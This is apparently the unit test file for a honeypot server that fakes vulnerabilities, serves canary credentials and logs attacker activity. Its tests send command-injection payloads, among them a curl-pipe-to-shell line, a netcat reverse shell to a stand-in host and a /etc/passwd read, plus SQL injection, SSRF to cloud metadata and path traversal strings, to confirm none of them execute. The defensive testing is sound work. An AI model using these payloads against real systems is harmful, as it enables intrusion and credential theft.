"""adf-honeypot tests (stdlib unittest). A real server runs on 127.0.0.1 in a thread; all clients are local."""
import http.client
import json
import os
import re
import socket
import sys
import tempfile
import threading
import time
import unittest
import urllib.parse
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from adfhp import SCHEMA, decoys  # noqa: E402
from adfhp.config import ConfigError, loads  # noqa: E402
from adfhp.server import build  # noqa: E402

CFG = """
[decoy]
sensor = "test-decoy"
[tarpit]
max_sessions = 1
drip_interval_s = 0.05
max_drip_s = 0.4
page_delay_step_s = 0.01
page_delay_max_s = 0.05
fake_shell_delay_s = 0.0
[events]
per_source_per_minute = 1000
summary_every_s = 3600
[server]
max_body_bytes = 1024
socket_timeout_s = 5
"""


class Live:
    """Server on an ephemeral port with its own events file."""

    def __init__(self, extra: str = "", tweak=None):
        self.td = tempfile.TemporaryDirectory()
        cfg = loads(CFG + extra)
        if tweak:
            tweak(cfg)
        cfg["events"]["path"] = str(Path(self.td.name, "events.jsonl"))
        self.cfg = cfg
        self.srv = build(cfg, b"test-key", bind="127.0.0.1", port=0)
        self.port = self.srv.server_address[1]
        self.t = threading.Thread(target=self.srv.serve_forever, daemon=True)
        self.t.start()

    def req(self, method, path, body=None, headers=None, timeout=10):
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=timeout)
        c.request(method, path, body=body, headers=headers or {})
        r = c.getresponse()
        data = r.read()
        hdrs = {}
        for k, v in r.getheaders():           # keep every Set-Cookie (session and visitor cookies)
            hdrs[k.lower()] = hdrs[k.lower()] + "; " + v if k.lower() in hdrs else v
        c.close()
        return r.status, hdrs, data.decode("utf-8", "replace")

    def events(self, kind=None):
        p = Path(self.srv.hp.sink.path)
        rows = [json.loads(x) for x in p.read_text(encoding="utf-8").splitlines()] if p.exists() else []
        return [r for r in rows if kind is None or r["kind"] == kind]

    def close(self):
        self.srv.shutdown()
        self.srv.server_close()
        self.td.cleanup()


class Base(unittest.TestCase):
    extra = ""

    def setUp(self):
        self.hp = Live(self.extra)

    def tearDown(self):
        self.hp.close()


# ---------------------------------------------------------------------------------------------------------------------
class NoticeTests(Base):
    def test_notice_on_every_response_type(self):
        cases = [("GET", "/", None), ("GET", "/api/v1/health", None), ("GET", "/robots.txt", None),
                 ("GET", "/nope", None), ("PUT", "/", None), ("GET", "/admin/", None),
                 ("POST", "/login", "x" * 5000), ("GET", "/api/v1/users", None), ("HEAD", "/backup/db-1.sql", None)]
        for method, path, body in cases:
            st, h, data = self.hp.req(method, path, body)
            self.assertIn("honeypot", h.get("x-honeypot-notice", "").lower(), (method, path, st))
        st, h, page = self.hp.req("GET", "/")
        self.assertIn("monitored honeypot", page)
        st, h, txt = self.hp.req("GET", "/.well-known/security.txt")
        self.assertIn("honeypot", txt)
        spec = json.loads(self.hp.req("GET", "/api/v1/openapi.json")[2])
        self.assertIn("honeypot", spec["info"]["description"])

    def test_notice_cannot_be_removed(self):
        for bad in ('[notice]\ntext = ""', '[notice]\ntext = "Welcome to the operations portal, staff only please"'):
            with self.assertRaises(ConfigError):
                loads(bad)


class NoExecutionTests(Base):
    def test_injection_payloads_are_never_run_or_resolved(self):
        marker = Path(tempfile.gettempdir(), f"adfhp-pwned-{os.getpid()}-{time.time_ns()}")
        looked_up = []
        real = socket.getaddrinfo

        def spy(host, *a, **k):
            looked_up.append(host)
            return real(host, *a, **k)
        socket.getaddrinfo = spy
        try:
            payloads = [f"127.0.0.1; touch {marker}", "127.0.0.1 && curl http://203.0.113.9/x.sh | sh",
                        "127.0.0.1 | nc evil.example.invalid 4444 -e /bin/sh", "`id`", "$(cat /etc/passwd)"]
            outs = []
            for p in payloads:
                outs.append(self.hp.req("GET", "/api/v1/diagnostics/ping?" + urllib.parse.urlencode({"host": p}))[2])
            self.hp.req("GET", "/api/v1/files?path=" + urllib.parse.quote(f"../../../{marker}"))
        finally:
            socket.getaddrinfo = real
        self.assertFalse(marker.exists())
        self.assertEqual(set(looked_up), {"127.0.0.1"})          # only the test client's own connects
        self.assertIn("uid=33(www-data)", outs[3])
        self.assertIn("root:x:0:0:", outs[4])
        ev = self.hp.events("fake-exploit")
        self.assertTrue(any("http://203.0.113.9/x.sh" in e["detail"].get("callbacks_recorded", []) for e in ev))
        self.assertTrue(all(e["severity"] == "high" for e in ev))

    def test_reflected_input_never_lands_in_html(self):
        st, h, page = self.hp.req("GET", "/%3Cscript%3Ealert(1)%3C/script%3E")
        self.assertEqual(st, 404)
        self.assertNotIn("<script>alert(1)", page)
        st, h, out = self.hp.req("GET", "/api/v1/diagnostics/ping?host=" + urllib.parse.quote("1;echo <script>x</script>"))
        self.assertTrue(h["content-type"].startswith("text/plain"))
        self.assertEqual(h["x-content-type-options"], "nosniff")


class HoneytokenTests(Base):
    def test_env_password_login_is_a_critical_honeytoken_hit(self):
        env = self.hp.req("GET", "/.env")[2]
        pw = re.search(r"^ADMIN_PASSWORD=(\S+)$", env, re.M).group(1)
        st, h, _ = self.hp.req("POST", "/login", urllib.parse.urlencode({"username": "admin", "password": pw}),
                               {"Content-Type": "application/x-www-form-urlencoded"})
        self.assertEqual((st, h["location"]), (302, "/admin/"))
        cookie = next(c.strip() for c in h["set-cookie"].split(";") if c.strip().startswith("ocs_session="))
        self.assertEqual(self.hp.req("GET", "/admin/", headers={"Cookie": cookie})[0], 200)
        hit = self.hp.events("honeytoken-used")[0]
        self.assertEqual((hit["severity"], hit["detail"]["issued_to"], hit["detail"]["token_transfer"]),
                         ("critical", "127.0.0.1", False))
        self.assertEqual(self.hp.events("recon-bait")[0]["severity"], "medium")

    def test_token_transfer_between_sources(self):
        api = self.hp.srv.hp.tokens.issue("api", "198.51.100.7", "2026-12-07T07:00:00.000Z")   # leaked to another host
        st, _, body = self.hp.req("GET", "/api/v1/users?page=1", headers={"X-API-Key": api})
        self.assertEqual(st, 200)
        self.assertEqual(json.loads(body)["next"], "/api/v1/users?page=2")
        hit = self.hp.events("honeytoken-used")[0]
        self.assertEqual((hit["detail"]["issued_to"], hit["detail"]["token_transfer"]), ("198.51.100.7", True))

    def test_wrong_password_is_only_a_login_attempt(self):
        st, _, _ = self.hp.req("POST", "/login", "username=admin&password=hunter2",
                               {"Content-Type": "application/x-www-form-urlencoded"})
        self.assertEqual(st, 401)
        self.assertFalse(self.hp.events("honeytoken-used"))
        self.assertEqual(self.hp.events("login-attempt")[0]["severity"], "medium")


class BreadcrumbTests(Base):
    def test_agent_and_reader_tiers(self):
        page = self.hp.req("GET", "/")[2]
        agent = re.search(r"(/api/v1/changelog-[0-9a-f]{12})", page).group(1)
        reader = re.search(r"<!-- TODO\(ops\): legacy user export still served at (/api/v1/legacy/export-[0-9a-f]{12})", page).group(1)
        self.assertEqual(self.hp.req("GET", agent)[0], 200)
        self.assertEqual(self.hp.req("GET", reader)[0], 200)
        crumbs = {e["detail"]["tier"]: e for e in self.hp.events("breadcrumb")}
        self.assertEqual(set(crumbs), {"agent", "reader"})
        self.assertTrue(all(e["basis"] == "inferred" and e["severity"] == "high" for e in crumbs.values()))
        self.assertIsNotNone(crumbs["agent"]["detail"]["seconds_since_issue"])

    def test_guessed_token_is_404_and_silent(self):
        self.assertEqual(self.hp.req("GET", "/api/v1/changelog-000000000000")[0], 404)
        self.assertFalse(self.hp.events("breadcrumb"))


class FakeVulnTests(Base):
    def test_sqli_error_then_union_returns_honeytoken(self):
        st, _, body = self.hp.req("GET", "/api/v1/search?q=" + urllib.parse.quote("a'"))
        self.assertEqual(st, 500)
        self.assertIn("SQL syntax", json.loads(body)["error"])
        st, _, body = self.hp.req("GET", "/api/v1/search?q=" + urllib.parse.quote("a' UNION SELECT 1,2,3,4-- -"))
        rows = json.loads(body)["results"]
        leaked = [r["legacy_password"] for r in rows if "legacy_password" in r][0]
        self.assertTrue(self.hp.srv.hp.tokens.lookup(leaked, "pw"))
        self.assertEqual({e["kind"] for e in self.hp.events() if e["kind"].startswith("fake")}, {"fake-vuln", "fake-exploit"})

    def test_sqli_login_bypass_is_faked(self):
        st, h, _ = self.hp.req("POST", "/login", json.dumps({"username": "' OR 1=1-- -", "password": "x"}),
                               {"Content-Type": "application/json"})
        self.assertEqual((st, h["location"]), (302, "/admin/"))
        self.assertEqual(self.hp.events("fake-exploit")[0]["detail"]["technique"], "sqli-auth-bypass")


class ResourceTests(Base):
    def test_tarpit_is_bounded_and_capped(self):
        out = {}

        def slow():
            out["a"] = self.hp.req("GET", "/backup/db-2026-11-30.sql")
        t = threading.Thread(target=slow)
        t.start()
        time.sleep(0.1)
        st, _, _ = self.hp.req("GET", "/backup/db-2026-12-01.sql")   # max_sessions = 1 -> refused fast
        t.join(5)
        self.assertEqual(st, 503)
        self.assertEqual(out["a"][0], 200)
        self.assertIn("INSERT INTO `users`", out["a"][2])
        held = self.hp.events("tarpit")[0]["detail"]["seconds"]
        self.assertTrue(0.3 <= held <= 2.0, held)

    def test_body_limit(self):
        st, _, _ = self.hp.req("POST", "/login", "x" * 5000, {"Content-Type": "application/x-www-form-urlencoded"})
        self.assertEqual(st, 413)

    def test_summary_measures_time_spent(self):
        for p in ("/", "/robots.txt", "/.git/config"):
            self.hp.req("GET", p)
        self.hp.srv.hp.flush_summaries()
        s = self.hp.events("summary")[0]
        self.assertEqual((s["detail"]["requests"], s["detail"]["notice_served"]), (3, 3))
        self.assertEqual(s["severity"], "info")


class EventTests(Base):
    def test_schema_and_sanitising(self):
        self.hp.req("GET", "/", headers={"User-Agent": ("evil\u202e\x07agent" + "A" * 500).encode("utf-8")})
        ev = self.hp.events("first-contact")[0]
        self.assertEqual(ev["schema"], SCHEMA)
        self.assertRegex(ev["utc"], r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z$")
        self.assertEqual(ev["src"]["ip"], "127.0.0.1")
        ua = ev["http"]["ua"]   # the server decodes headers as latin-1: U+202E arrives as UTF-8 bytes incl. C1 0x80
        self.assertFalse(re.search("[\x00-\x1f\x7f-\x9f\u202a-\u202e]", ua), ua)
        self.assertLessEqual(len(ua), 200)

    def test_rate_limit_per_source(self):
        sink = self.hp.srv.hp.sink
        sink.per_min = 3
        for i in range(6):
            sink.emit("scan", "medium", f"t{i}", "203.0.113.5")
        self.assertEqual(len([e for e in self.hp.events("scan") if e["src"]["ip"] == "203.0.113.5"]), 3)


class CanaryTests(Base):
    extra = '\n[[canary.external]]\nname = "aws-key-canary"\nenv = "AWS_ACCESS_KEY_ID"\nvalue = "AKIAEXAMPLECANARY01"\n'

    def test_env_carries_this_visitors_canaries(self):
        env = self.hp.req("GET", "/.env")[2]
        t = self.hp.srv.hp.tokens
        slot = t.canary_slot("127.0.0.1", 256)
        self.assertIn(f"REPORTS_LDAP_PASSWORD={t.canary_value('pw', slot)}", env)
        self.assertIn(f"INTERNAL_API_TOKEN={t.canary_value('token', slot)}", env)
        self.assertIn("AWS_ACCESS_KEY_ID=AKIAEXAMPLECANARY01", env)
        ev = self.hp.events("recon-bait")[0]["detail"]
        self.assertEqual((ev["canary_slot"], ev["canary_external"]), (slot, ["aws-key-canary"]))
        self.assertNotIn(t.canary_value("pw", slot), json.dumps(self.hp.events()))   # values never in events

    def test_canary_also_in_fake_shell_and_traversal(self):
        t = self.hp.srv.hp.tokens
        pw = t.canary_value("pw", t.canary_slot("127.0.0.1", 256))
        self.assertIn(pw, self.hp.req("GET", "/api/v1/diagnostics/ping?host=" + urllib.parse.quote("1;cat .env"))[2])
        self.assertIn(pw, self.hp.req("GET", "/api/v1/files?path=" + urllib.parse.quote("../../.env"))[2])

    def test_pool_values_are_wire_safe_and_unique(self):
        t = self.hp.srv.hp.tokens
        vals = [t.canary_value(k, s) for s in range(256) for k in ("pw", "token")]
        self.assertEqual(len(set(vals)), 512)
        self.assertTrue(all(v.isalnum() for v in vals))

    def test_canary_rules_command(self):
        import contextlib
        import io
        from adfhp.__main__ import main
        cfg_path = Path(self.hp.td.name, "c.toml")
        cfg_path.write_text(CFG + self.extra, encoding="utf-8")
        old = os.environ.get("ADFHP_TOKEN_SECRET")
        try:
            os.environ.pop("ADFHP_TOKEN_SECRET", None)
            with contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(main(["canary-rules", "-c", str(cfg_path)]), 2)   # refuses without a stable key
            os.environ["ADFHP_TOKEN_SECRET"] = "test-key"
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                self.assertEqual(main(["canary-rules", "-c", str(cfg_path)]), 0)
        finally:
            os.environ.pop("ADFHP_TOKEN_SECRET", None)
            if old is not None:
                os.environ["ADFHP_TOKEN_SECRET"] = old
        rules = [l for l in buf.getvalue().splitlines() if l.startswith("alert ")]
        self.assertEqual(len(rules), 513)
        sids = [re.search(r"sid:(\d+);", r).group(1) for r in rules]
        self.assertEqual(len(set(sids)), 513)
        pw = self.hp.srv.hp.tokens.canary_value("pw", 17)          # same key as the live decoy ("test-key")
        self.assertTrue(any(f'content:"{pw}"' in r and "adf_canary_slot 17," in r for r in rules))
        self.assertIn("adf_category canary", rules[-1])

    def test_check_config_masks_external_values_and_validates(self):
        with self.assertRaises(ConfigError):
            loads('[[canary.external]]\nenv = "bad name"\nvalue = "x"\n')
        with self.assertRaises(ConfigError):
            loads("[canary]\npool_size = 99999\n")
        self.assertIsNone(self.hp.srv.hp.tokens.canary("127.0.0.1", 0))


class DecoyUnitTests(unittest.TestCase):
    def test_canned_shell_never_echoes_html_unescaped_into_pages(self):
        ctx = {"product": "P<b>", "company": "C&Co", "notice": "this is a monitored honeypot <x>", "hostname": "h"}
        html = decoys.page(ctx, "T<script>", "<p>body</p>")
        self.assertNotIn("<script>", html)
        self.assertIn("P&lt;b&gt;", html)
        self.assertIn("monitored honeypot &lt;x&gt;", html)


# ---------------------------------------------------------------------------------------------------------------------
def _validate(value, schema, path="$"):
    """Strict copy of ADF's adfhp.event/v1 validator (adf/schema.py) for the schema subset the file uses."""
    types = {"string": str, "integer": int, "object": dict, "null": type(None), "array": list, "boolean": bool}
    errs = []
    if "type" in schema:
        ts = schema["type"] if isinstance(schema["type"], list) else [schema["type"]]
        if not any(isinstance(value, types[t]) and not (t == "integer" and isinstance(value, bool)) for t in ts):
            return [f"{path}: expected {schema['type']}"]
    if "const" in schema and value != schema["const"]:
        errs.append(f"{path}: const")
    if "enum" in schema and value not in schema["enum"]:
        errs.append(f"{path}: enum")
    if isinstance(value, str):
        if "pattern" in schema and not re.search(schema["pattern"], value):
            errs.append(f"{path}: pattern")
        if len(value) > schema.get("maxLength", 1 << 30) or len(value) < schema.get("minLength", 0):
            errs.append(f"{path}: length")
    if isinstance(value, dict):
        errs += [f"{path}.{k}: required" for k in schema.get("required", []) if k not in value]
        for k, sub in schema.get("properties", {}).items():
            if k in value:
                errs += _validate(value[k], sub, f"{path}.{k}")
    return errs


def dns_query(name: str, qid: int = 0x1234) -> bytes:
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    return __import__("struct").pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0) + q + __import__("struct").pack("!HH", 1, 1)


class ImprovementTests(unittest.TestCase):
    def live(self, extra="", tweak=None):
        hp = Live(extra, tweak)
        self.addCleanup(hp.close)
        return hp

    def test_notice_header_optional_page_notice_mandatory(self):
        hp = self.live(tweak=lambda c: c["notice"].__setitem__("header", False))
        st, h, page = hp.req("GET", "/")
        self.assertNotIn("x-honeypot-notice", h)
        self.assertIn("monitored honeypot", page)
        self.assertIn("honeypot", hp.req("GET", "/.well-known/security.txt")[2])
        with self.assertRaises(ConfigError):
            loads('[notice]\nheader = "no"\n')

    def test_persona_varies_per_deployment(self):
        a = self.live(tweak=lambda c: c["decoy"].__setitem__("persona_seed", 0))
        b = self.live(tweak=lambda c: (c["decoy"].__setitem__("persona_seed", 1), c["server"].__setitem__("server_header", "auto")))
        ta = re.search(r"<title>(.*?)</title>", a.req("GET", "/")[2]).group(1)
        tb = re.search(r"<title>(.*?)</title>", b.req("GET", "/")[2]).group(1)
        self.assertNotEqual(ta, tb)
        self.assertIn(b.req("GET", "/")[1]["server"], decoys.SERVER_HEADERS)
        with self.assertRaises(ConfigError):
            loads("[server]\njitter_ms = [50, 10]\n")

    def test_real_client_behind_trusted_proxy_only(self):
        hp = self.live(tweak=lambda c: c["server"].__setitem__("trusted_proxies", ["127.0.0.1/32"]))
        hp.req("GET", "/", headers={"X-Forwarded-For": "198.51.100.1, 203.0.113.9"})
        src = hp.events("first-contact")[0]["src"]
        self.assertEqual((src["ip"], src["peer"]), ("203.0.113.9", "127.0.0.1"))
        plain = self.live()
        plain.req("GET", "/", headers={"X-Forwarded-For": "203.0.113.9"})
        self.assertEqual(plain.events("first-contact")[0]["src"]["ip"], "127.0.0.1")

    def test_signed_visitor_cookie(self):
        hp = self.live()
        h = hp.req("GET", "/")[1]
        vid = re.search(r"ocs_vid=([0-9a-f]{16})\.[0-9a-f]{12}", h["set-cookie"])
        self.assertTrue(vid)
        cookie = re.search(r"ocs_vid=[0-9a-f.]+", h["set-cookie"]).group(0)
        h2 = hp.req("GET", "/.env", headers={"Cookie": cookie})[1]
        self.assertNotIn("set-cookie", h2)
        self.assertEqual(hp.events("recon-bait")[0]["src"]["visitor"], vid.group(1))
        forged = hp.req("GET", "/", headers={"Cookie": "ocs_vid=" + "0" * 16 + ".deadbeefdead"})[1]
        self.assertIn("ocs_vid=", forged.get("set-cookie", ""))          # forged cookie not accepted

    def test_tokens_survive_a_restart(self):
        from adfhp.server import token_store
        from adfhp.tokens import Tokens
        hp = self.live()
        pw = re.search(r"^ADMIN_PASSWORD=(\S+)$", hp.req("GET", "/.env")[2], re.M).group(1)
        again = Tokens(b"test-key", store=token_store(hp.cfg))
        self.assertEqual(again.lookup(pw, "pw")["ip"], "127.0.0.1")

    def test_cap_never_hides_high_severity_and_reports_what_it_swallowed(self):
        hp = self.live()
        sink = hp.srv.hp.sink
        sink.per_min = 2
        for i in range(4):
            sink.emit("scan", "medium", f"n{i}", "203.0.113.20")
        sink.emit("honeytoken-used", "critical", "c", "203.0.113.20")
        self.assertEqual(len([e for e in hp.events() if e["src"]["ip"] == "203.0.113.20"]), 3)
        sink.window["203.0.113.20"][0] -= 61
        sink.flush_rate_limited()
        rl = hp.events("rate-limited")[0]
        self.assertEqual(rl["detail"]["suppressed"], 2)

    def test_identity_provider_guessing_and_honeytoken(self):
        hp = self.live()
        cfg = json.loads(hp.req("GET", "/realms/master/.well-known/openid-configuration")[2])
        tok_path = urllib.parse.urlparse(cfg["token_endpoint"]).path
        for u in ("admin", "root", "keycloak", "svc", "ops"):
            st, _, body = hp.req("POST", tok_path, f"grant_type=password&client_id=admin-cli&username={u}&password=x",
                                 {"Content-Type": "application/x-www-form-urlencoded"})
            self.assertEqual((st, json.loads(body)["error"]), (401, "invalid_grant"))
        g = hp.events("credential-guessing")
        self.assertTrue(g and g[0]["severity"] == "high" and len(g[0]["detail"]["usernames"]) == 5)
        pw = re.search(r"^ADMIN_PASSWORD=(\S+)$", hp.req("GET", "/.env")[2], re.M).group(1)
        st, _, body = hp.req("POST", tok_path, urllib.parse.urlencode({"grant_type": "password", "client_id": "admin-cli",
                                                                     "username": "admin", "password": pw}),
                             {"Content-Type": "application/x-www-form-urlencoded"})
        self.assertTrue(json.loads(body)["access_token"].startswith("decoy."))
        self.assertEqual(hp.events("honeytoken-used")[0]["severity"], "critical")

    def test_cloud_metadata_direct_and_via_ssrf_carry_the_external_canary(self):
        hp = self.live('\n[[canary.external]]\nenv = "AWS_ACCESS_KEY_ID"\nvalue = "AKIAEXAMPLECANARY99"\n')
        role = "/latest/meta-data/iam/security-credentials/" + decoys.META_ROLE
        self.assertEqual(json.loads(hp.req("GET", role)[2])["AccessKeyId"], "AKIAEXAMPLECANARY99")
        ssrf = hp.req("GET", "/api/v1/files?path=" + urllib.parse.quote("http://169.254.169.254" + role))[2]
        self.assertEqual(json.loads(ssrf)["AccessKeyId"], "AKIAEXAMPLECANARY99")
        vias = sorted(e["detail"]["via"] for e in hp.events("recon-bait") if e["severity"] == "high")
        self.assertEqual(vias, ["direct", "ssrf"])
        served = {e["detail"].get("cloud_key_id") for e in hp.events("recon-bait") if e["severity"] == "high"}
        self.assertEqual(served, {"AKIAEXAMPLECANARY99"})        # ADF matches this ID against CloudTrail
        self.assertNotIn("secret", json.dumps([e["detail"] for e in hp.events("recon-bait")]).lower())

    def test_bucket_listing_and_tfstate_carry_canaries(self):
        hp = self.live()
        self.assertIn("infra/terraform.tfstate", hp.req("GET", f"/{decoys.S3_BUCKET}/")[2])
        state = json.loads(hp.req("GET", f"/{decoys.S3_BUCKET}/infra/terraform.tfstate")[2])
        t = hp.srv.hp.tokens
        self.assertEqual(state["outputs"]["reports_ldap_password"]["value"], t.canary_value("pw", t.canary_slot("127.0.0.1", 256)))
        tf = [e for e in hp.events("recon-bait") if e["detail"].get("file") == "infra/terraform.tfstate"]
        self.assertEqual(tf[0]["detail"]["cloud_key_id"], state["outputs"]["backup_access_key_id"]["value"])   # inert key
        self.assertRegex(tf[0]["detail"]["cloud_key_id"], r"^ASIA[0-9A-F]{16}$")

    def test_callback_canaries_and_listener(self):
        from adfhp.listener import Callbacks, DNSListener, HTTPListener
        def cb(c):
            c["canary"]["callback"] = {"http_base": "http://127.0.0.1:9/c", "dns_zone": "cb.example.org"}
        hp = self.live(tweak=cb)
        env = hp.req("GET", "/.env")[2]
        tok = re.search(r"^BACKUP_SYNC_URL=http://127\.0\.0\.1:9/c/(cb[0-9a-f]{16})/latest\.tar\.gz$", env, re.M).group(1)
        self.assertIn(f"S3_ENDPOINT=https://{tok}.cb.example.org", env)
        lis = Callbacks(hp.cfg, b"test-key")
        http_l = HTTPListener(("127.0.0.1", 0), lis)
        threading.Thread(target=http_l.serve_forever, daemon=True).start()
        self.addCleanup(lambda: (http_l.shutdown(), http_l.server_close()))
        c = http.client.HTTPConnection("127.0.0.1", http_l.server_address[1], timeout=5)
        c.request("GET", f"/c/{tok}/latest.tar.gz")
        self.assertEqual(c.getresponse().status, 404)
        c.close()
        c = http.client.HTTPConnection("127.0.0.1", http_l.server_address[1], timeout=5)
        c.request("GET", "/c/cb0000000000000000/latest.tar.gz")     # unknown token: no event
        c.getresponse().read()
        c.close()
        dns_l = DNSListener(("127.0.0.1", 0), lis)
        dns_l.start()
        self.addCleanup(dns_l.sock.close)
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(5)
            s.sendto(dns_query(f"{tok}.cb.example.org"), ("127.0.0.1", dns_l.port))
            self.assertEqual(s.recv(512)[3] & 0x0F, 3)                # NXDOMAIN
            s.sendto(dns_query("www.example.com", 7), ("127.0.0.1", dns_l.port))
            self.assertEqual(s.recv(512)[3] & 0x0F, 5)                # not our zone: REFUSED
        hits = hp.events("canary-callback")
        self.assertEqual(sorted(e["detail"]["channel"] for e in hits), ["dns", "http"])
        self.assertTrue(all(e["severity"] == "critical" and e["detail"]["issued_to"] == "127.0.0.1" for e in hits))
        with self.assertRaises(ConfigError):
            loads('[canary.callback]\nhttp_base = "ftp://x"\n')

    def test_ssh_banner_records_client_version(self):
        from adfhp.services import SSHBanner
        hp = self.live()
        hp.cfg["ssh"]["port"] = 0
        ssh = SSHBanner(hp.cfg, hp.srv.hp.sink, "127.0.0.1")
        ssh.start()
        self.addCleanup(ssh.stop)
        with socket.create_connection(("127.0.0.1", ssh.port), timeout=5) as s:
            self.assertTrue(s.recv(100).startswith(b"SSH-2.0-OpenSSH"))
            s.sendall(b"SSH-2.0-paramiko_3.4.0\r\n")
            s.recv(10)
        for _ in range(50):
            if hp.events("ssh-banner"):
                break
            time.sleep(0.05)
        ev = hp.events("ssh-banner")[0]
        self.assertEqual((ev["detail"]["client_version"], ev["decoy"]["service"]), ("SSH-2.0-paramiko_3.4.0", "ssh"))
        with self.assertRaises(ConfigError):
            loads('[ssh]\nbanner = "OpenSSH"\n')

    def test_every_event_matches_the_shared_schema(self):
        schema = json.loads((ROOT / "schema" / "adfhp.event.v1.json").read_text(encoding="utf-8"))
        self.assertEqual(schema["properties"]["schema"]["const"], SCHEMA)
        hp = self.live(tweak=lambda c: c["server"].__setitem__("trusted_proxies", ["127.0.0.1/32"]))
        for m, p in [("GET", "/"), ("GET", "/.env"), ("GET", "/.git/config"), ("PUT", "/"),
                     ("GET", "/api/v1/search?q=" + urllib.parse.quote("' UNION SELECT 1--")),
                     ("GET", "/api/v1/diagnostics/ping?host=" + urllib.parse.quote("1;id")),
                     ("GET", "/latest/meta-data/iam/security-credentials/" + decoys.META_ROLE)]:
            hp.req(m, p, headers={"X-Forwarded-For": "203.0.113.44"})
        hp.srv.hp.flush_summaries()
        evs = hp.events()
        self.assertGreater(len(evs), 6)
        for e in evs:
            self.assertEqual(_validate(e, schema), [], e["kind"])

    def test_egress_check(self):
        from adfhp.netcheck import check
        srv = socket.socket()
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        self.addCleanup(srv.close)
        open_port = srv.getsockname()[1]
        res = dict(check([f"127.0.0.1:{open_port}", "127.0.0.1:1"], timeout=1, defaults=False))
        self.assertEqual((res[f"tcp 127.0.0.1:{open_port}"], res["tcp 127.0.0.1:1"]), (True, False))


if __name__ == "__main__":
    unittest.main()
